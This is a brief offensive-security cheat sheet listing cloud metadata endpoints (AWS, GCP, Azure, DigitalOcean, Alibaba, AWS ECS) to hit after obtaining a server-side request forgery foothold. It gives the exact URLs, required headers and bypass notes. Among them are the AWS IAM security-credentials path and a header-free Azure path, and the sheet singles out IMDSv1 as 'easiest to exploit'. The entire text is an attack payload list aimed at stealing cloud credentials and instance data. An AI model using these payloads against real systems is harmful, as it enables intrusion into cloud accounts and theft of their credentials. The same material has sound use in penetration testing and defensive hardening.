# Cloud metadata endpoints

Once you have any SSRF primitive, identify the hosting provider first, then hit the matching
endpoint below.

| Cloud | Endpoint | Required headers | Notes |
|---|---|---|---|
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | none | direct GET, easiest to exploit |
| AWS IMDSv2 | `http://169.254.169.254/latest/api/token` (PUT), then use the token | `X-aws-ec2-metadata-token: <token>` | blocks plain SSRF; also reduces the hop limit |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` | header is mandatory; `http://metadata` also works as a shorthand |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` | header mandatory, except `/metadata/v1/instanceinfo` which works without it |
| Azure WireServer | `http://168.63.129.16/machine/` | — | internal VM config endpoint |
| DigitalOcean | `http://169.254.169.254/metadata/v1/` | — | no header needed |
| Alibaba | `http://100.100.100.200/latest/meta-data/` | — | |
| AWS ECS | `http://169.254.170.2/v2/credentials/<GUID>` | — | needs the GUID from an env var |
